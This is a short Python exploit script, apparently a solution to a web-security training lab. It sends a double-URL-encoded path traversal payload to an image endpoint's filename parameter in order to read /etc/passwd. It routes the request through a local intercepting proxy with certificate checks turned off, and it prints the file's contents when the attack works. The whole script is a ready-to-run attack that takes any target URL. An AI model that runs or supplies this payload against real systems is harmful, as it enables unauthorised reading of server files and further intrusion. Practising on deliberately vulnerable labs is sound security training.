import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def path_traversal(url):
	request_url=url+'/image?filename=%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%36%35%25%37%34%25%36%33%25%32%66%25%37%30%25%36%31%25%37%33%25%37%33%25%37%37%25%36%34'
	response=requests.get(request_url,verify=False,proxies=proxies)
	if 'root:x' in response.text:
		print("[+] Success the server is vulnerable to path traversal")
		print("[+] The contents of /etc/passwd is :\n",response.text)
	else:
		print("[-] Failed directory traversal")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	path_traversal(url)
